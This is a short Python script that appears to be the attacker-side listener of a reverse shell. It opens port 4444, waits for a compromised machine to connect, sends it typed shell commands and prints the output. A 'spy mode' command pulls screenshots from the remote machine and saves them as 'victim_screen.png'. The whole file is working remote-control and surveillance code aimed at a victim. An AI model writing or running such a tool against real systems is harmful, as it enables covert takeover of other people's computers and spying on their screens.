import socket

SERVER_IP = "0.0.0.0"
SERVER_PORT = 4444

server = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
server.bind((SERVER_IP, SERVER_PORT))
server.listen(1)

print(f"[*] Server listening on {SERVER_IP}:{SERVER_PORT}")
client_socket, client_address = server.accept()
print(f"[+] Accepted connection from: {client_address}")

while True:
    command = input("Shell> ")

    if command == "exit":
        break

    # Send the command
    client_socket.send(command.encode())

    # --- SPY MODE HANDLER ---
    if command == "screenshot":
        # 1. Listen for the file size first
        header = client_socket.recv(1024).decode()

        if "SIZE" in header:
            # Extract the size number (e.g., "SIZE 50000" -> 50000)
            file_size = int(header.split()[1])
            print(f"[*] Receiving Screenshot... Size: {file_size} bytes")

            # 2. Receive the image data
            # We use a huge buffer to grab it all
            image_data = client_socket.recv(file_size + 1024)

            # 3. Save it to your computer
            with open("victim_screen.png", "wb") as f:  # 'wb' = Write Binary
                f.write(image_data)

            print("[+] Screenshot saved as 'victim_screen.png'!")
        else:
            print(f"[-] Failed. Client sent: {header}")

    # --- NORMAL COMMAND HANDLER ---
    else:
        answer = client_socket.recv(1024).decode()
        print(answer)

client_socket.close()